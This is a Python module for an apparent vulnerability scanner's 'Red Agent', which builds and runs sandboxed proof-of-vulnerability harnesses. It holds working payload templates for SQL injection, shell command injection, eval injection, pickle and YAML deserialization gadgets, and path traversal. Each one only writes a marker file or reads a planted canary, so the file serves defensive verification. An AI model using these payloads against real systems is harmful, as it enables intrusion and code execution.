import json
import os
import subprocess
import sys
import tempfile
import textwrap
import time
from dataclasses import dataclass
from enum import Enum
from pathlib import Path
from typing import List, Optional, Sequence, Tuple

from aegis.callgraph import CallGraphBuilder
from aegis.models import VulnerabilityFinding


class PoVStatus(str, Enum):
    CONFIRMED = "CONFIRMED"
    NOT_EXPLOITABLE = "NOT_EXPLOITABLE"
    UNSUPPORTED = "UNSUPPORTED"
    ERROR = "ERROR"


@dataclass(frozen=True)
class PoVResult:
    rule_id: str
    cwe_id: str
    file_path: str
    function_name: str
    line: int
    status: PoVStatus
    payload_summary: str
    evidence: str
    harness_code: str
    elapsed_ms: float


_HARNESS_LOADER_PRELUDE = textwrap.dedent(
    """
    import importlib.util
    import inspect
    import json
    import os
    import sys
    from pathlib import Path

    def _load_target_fn(module_path: str, fn_name: str):
        spec = importlib.util.spec_from_file_location("_aegis_target", module_path)
        if spec is None or spec.loader is None:
            raise RuntimeError(f"Could not load module: {module_path}")
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        if "." in fn_name:
            cls_name, method_name = fn_name.split(".", 1)
            cls = getattr(mod, cls_name)
            return getattr(cls(), method_name)
        return getattr(mod, fn_name)

    def _emit(confirmed: bool, evidence: str) -> None:
        print(json.dumps({"confirmed": confirmed, "evidence": evidence}))
    """
).strip()


class RedAgent:
    """
    Stage 2 Red Agent: synthesizes and executes Proof-of-Vulnerability (PoV)
    harnesses inside isolated temporary workspaces with subprocess timeouts.
    """

    def __init__(self, timeout_sec: float = 5.0) -> None:
        self.timeout_sec = timeout_sec
        self._cg_builder = CallGraphBuilder()

    def verify_findings(
        self,
        target_file: Path,
        findings: Sequence[VulnerabilityFinding],
    ) -> List[PoVResult]:
        resolved = target_file.resolve()
        source = resolved.read_text(encoding="utf-8-sig")
        cg = self._cg_builder.build_from_source(source, filename=resolved.name)

        results: List[PoVResult] = []
        for finding in findings:
            fn_name = cg.get_enclosing_function(finding.line)
            if fn_name is None:
                results.append(
                    PoVResult(
                        rule_id=finding.rule_id,
                        cwe_id=finding.cwe_id,
                        file_path=finding.file_path,
                        function_name="<module>",
                        line=finding.line,
                        status=PoVStatus.UNSUPPORTED,
                        payload_summary="n/a",
                        evidence="Module-level finding (e.g., static secret) does not execute via a function PoV harness.",
                        harness_code="",
                        elapsed_ms=0.0,
                    )
                )
                continue

            results.append(
                self.verify_function(
                    target_file=resolved,
                    function_name=fn_name,
                    cwe_id=finding.cwe_id,
                    sink=finding.sink,
                    rule_id=finding.rule_id,
                    line=finding.line,
                    rel_path=finding.file_path,
                )
            )
        return results

    def verify_function(
        self,
        target_file: Path,
        function_name: str,
        cwe_id: str,
        sink: str = "",
        rule_id: str = "AEGIS-POV",
        line: int = 1,
        rel_path: Optional[str] = None,
    ) -> PoVResult:
        resolved = target_file.resolve()
        display_path = rel_path or resolved.name
        t0 = time.perf_counter()

        built = self._synthesize_harness(resolved, function_name, cwe_id, sink)
        if built is None:
            return PoVResult(
                rule_id=rule_id,
                cwe_id=cwe_id,
                file_path=display_path,
                function_name=function_name,
                line=line,
                status=PoVStatus.UNSUPPORTED,
                payload_summary="n/a",
                evidence=f"No runtime PoV template registered for {cwe_id}.",
                harness_code="",
                elapsed_ms=(time.perf_counter() - t0) * 1000.0,
            )

        payload_summary, harness_code = built
        status, evidence = self._execute_in_temp_workspace(harness_code)
        elapsed_ms = (time.perf_counter() - t0) * 1000.0

        return PoVResult(
            rule_id=rule_id,
            cwe_id=cwe_id,
            file_path=display_path,
            function_name=function_name,
            line=line,
            status=status,
            payload_summary=payload_summary,
            evidence=evidence,
            harness_code=harness_code,
            elapsed_ms=elapsed_ms,
        )

    def _synthesize_harness(
        self,
        target_file: Path,
        function_name: str,
        cwe_id: str,
        sink: str,
    ) -> Optional[Tuple[str, str]]:
        mod_repr = repr(str(target_file))
        fn_repr = repr(function_name)

        if cwe_id == "CWE-89":
            payload_desc = "' OR '1'='1"
            body = textwrap.dedent(
                f"""
                import sqlite3

                fn = _load_target_fn({mod_repr}, {fn_repr})
                conn = sqlite3.connect(":memory:")
                conn.execute("CREATE TABLE users (id INTEGER, username TEXT, email TEXT, role TEXT)")
                conn.execute("INSERT INTO users VALUES (1, 'alice', 'alice@example.com', 'user')")
                conn.execute("INSERT INTO users VALUES (2, 'admin', 'admin@example.com', 'admin')")
                conn.commit()

                payload = "' OR '1'='1"
                try:
                    rows = fn(conn, payload)
                except Exception as exc:
                    _emit(False, f"Target raised {{type(exc).__name__}}: {{exc}}")
                else:
                    if isinstance(rows, (list, tuple)) and len(rows) >= 2:
                        _emit(True, f"SQLi bypassed WHERE filter and leaked {{len(rows)}}/2 rows.")
                    else:
                        count = len(rows) if isinstance(rows, (list, tuple)) else 0
                        _emit(False, f"Query resisted SQLi tautology (returned {{count}} rows).")
                """
            ).strip()
            return payload_desc, f"{_HARNESS_LOADER_PRELUDE}\n\n{body}\n"

        if cwe_id == "CWE-78":
            sep = "&" if os.name == "nt" else ";"
            payload_desc = f'127.0.0.1 {sep} "<python>" trigger.py'
            body = textwrap.dedent(
                f"""
                fn = _load_target_fn({mod_repr}, {fn_repr})
                marker = Path("cmdi_pwned.txt")
                Path("trigger.py").write_text(
                    "from pathlib import Path\\nPath('cmdi_pwned.txt').write_text('AEGIS_POV_CMDI', encoding='utf-8')\\n",
                    encoding="utf-8",
                )
                sep = "&" if os.name == "nt" else ";"
                payload = f'127.0.0.1 {{sep}} "{{sys.executable}}" trigger.py'

                try:
                    fn(payload)
                except Exception as exc:
                    if marker.exists():
                        _emit(True, "Command injection created isolated marker file despite exception.")
                    else:
                        _emit(False, f"Target raised {{type(exc).__name__}}: {{exc}}")
                else:
                    if marker.exists() and marker.read_text(encoding="utf-8") == "AEGIS_POV_CMDI":
                        _emit(True, "Shell metacharacter injection executed arbitrary Python command and created marker file.")
                    else:
                        _emit(False, "Payload did not execute injected shell command.")
                """
            ).strip()
            return payload_desc, f"{_HARNESS_LOADER_PRELUDE}\n\n{body}\n"

        if cwe_id == "CWE-95":
            payload_desc = "__import__('pathlib').Path('eval_pwned.txt').write_text('AEGIS_POV_EVAL')"
            body = textwrap.dedent(
                f"""
                fn = _load_target_fn({mod_repr}, {fn_repr})
                marker = Path("eval_pwned.txt")
                payload = "__import__('pathlib').Path('eval_pwned.txt').write_text('AEGIS_POV_EVAL', encoding='utf-8')"

                try:
                    fn(payload)
                except Exception as exc:
                    if marker.exists():
                        _emit(True, "Code injection created marker file despite exception.")
                    else:
                        _emit(False, f"Target safely rejected dynamic expression ({{type(exc).__name__}}).")
                else:
                    if marker.exists() and marker.read_text(encoding="utf-8") == "AEGIS_POV_EVAL":
                        _emit(True, "Arbitrary Python expression executed via eval/exec and wrote marker file.")
                    else:
                        _emit(False, "Dynamic expression did not trigger code execution.")
                """
            ).strip()
            return payload_desc, f"{_HARNESS_LOADER_PRELUDE}\n\n{body}\n"

        if cwe_id == "CWE-502":
            is_yaml = "yaml" in sink.lower() or "yaml" in function_name.lower() or "config" in function_name.lower()
            if is_yaml:
                payload_desc = "!!python/object/apply:builtins.exec [<marker_write>]"
                body = textwrap.dedent(
                    f"""
                    fn = _load_target_fn({mod_repr}, {fn_repr})
                    marker = Path("deser_pwned.txt")
                    payload = (
                        "!!python/object/apply:builtins.exec\\n"
                        "- \\"from pathlib import Path; Path('deser_pwned.txt').write_text('AEGIS_POV_YAML', encoding='utf-8')\\"\\n"
                    )
                    try:
                        fn(payload)
                    except Exception as exc:
                        if marker.exists():
                            _emit(True, "Unsafe YAML deserialization executed code despite exception.")
                        else:
                            _emit(False, f"YAML parser safely rejected object tag ({{type(exc).__name__}}).")
                    else:
                        if marker.exists() and marker.read_text(encoding="utf-8") == "AEGIS_POV_YAML":
                            _emit(True, "Unsafe YAML loader instantiated python/object/apply and wrote marker file.")
                        else:
                            _emit(False, "YAML input did not trigger code execution.")
                    """
                ).strip()
                return payload_desc, f"{_HARNESS_LOADER_PRELUDE}\n\n{body}\n"

            payload_desc = "pickle __reduce__ -> builtins.exec(<marker_write>)"
            body = textwrap.dedent(
                f"""
                import pickle

                class _PoVGadget:
                    def __reduce__(self):
                        return (
                            exec,
                            ("from pathlib import Path; Path('deser_pwned.txt').write_text('AEGIS_POV_PICKLE', encoding='utf-8')",),
                        )

                fn = _load_target_fn({mod_repr}, {fn_repr})
                marker = Path("deser_pwned.txt")
                payload = pickle.dumps(_PoVGadget())

                try:
                    fn(payload)
                except Exception as exc:
                    if marker.exists():
                        _emit(True, "Unsafe pickle deserialization executed gadget despite exception.")
                    else:
                        _emit(False, f"Deserializer safely rejected binary gadget ({{type(exc).__name__}}).")
                else:
                    if marker.exists() and marker.read_text(encoding="utf-8") == "AEGIS_POV_PICKLE":
                        _emit(True, "Unsafe pickle.loads executed __reduce__ gadget and wrote marker file.")
                    else:
                        _emit(False, "Deserialization did not execute gadget.")
                """
            ).strip()
            return payload_desc, f"{_HARNESS_LOADER_PRELUDE}\n\n{body}\n"

        if cwe_id == "CWE-22":
            payload_desc = "../secret_canary.txt"
            body = textwrap.dedent(
                f"""
                fn = _load_target_fn({mod_repr}, {fn_repr})
                canary_token = "AEGIS_CANARY_TOKEN_42"
                Path("secret_canary.txt").write_text(canary_token, encoding="utf-8")
                reports_dir = Path("reports")
                reports_dir.mkdir(exist_ok=True)
                (reports_dir / "public.txt").write_text("public ok", encoding="utf-8")

                param_count = len(inspect.signature(fn).parameters)
                try:
                    if param_count >= 2:
                        content = fn(str(reports_dir), "../secret_canary.txt")
                    else:
                        content = fn("../secret_canary.txt")
                except Exception as exc:
                    _emit(False, f"Path access blocked or raised {{type(exc).__name__}}: {{exc}}")
                else:
                    if isinstance(content, str) and canary_token in content:
                        _emit(True, "Path traversal escaped base directory and read outside canary file.")
                    else:
                        _emit(False, "Target did not expose outside canary content.")
                """
            ).strip()
            return payload_desc, f"{_HARNESS_LOADER_PRELUDE}\n\n{body}\n"

        return None

    def _execute_in_temp_workspace(self, harness_code: str) -> Tuple[PoVStatus, str]:
        with tempfile.TemporaryDirectory(prefix="aegis_pov_") as tmp_dir:
            harness_path = Path(tmp_dir) / "pov_harness.py"
            harness_path.write_text(harness_code, encoding="utf-8")

            try:
                proc = subprocess.run(
                    [sys.executable, str(harness_path)],
                    cwd=tmp_dir,
                    capture_output=True,
                    text=True,
                    timeout=self.timeout_sec,
                    check=False,
                )
            except subprocess.TimeoutExpired:
                return PoVStatus.ERROR, f"PoV harness timed out after {self.timeout_sec:.2f}s."

            lines = [ln.strip() for ln in proc.stdout.splitlines() if ln.strip()]
            for line in reversed(lines):
                try:
                    parsed = json.loads(line)
                    if "confirmed" in parsed and "evidence" in parsed:
                        status = PoVStatus.CONFIRMED if parsed["confirmed"] else PoVStatus.NOT_EXPLOITABLE
                        return status, str(parsed["evidence"])
                except json.JSONDecodeError:
                    continue

            stderr_tail = proc.stderr.strip().splitlines()[-1] if proc.stderr.strip() else "no output"
            return PoVStatus.ERROR, f"Harness exited with code {proc.returncode}: {stderr_tail}"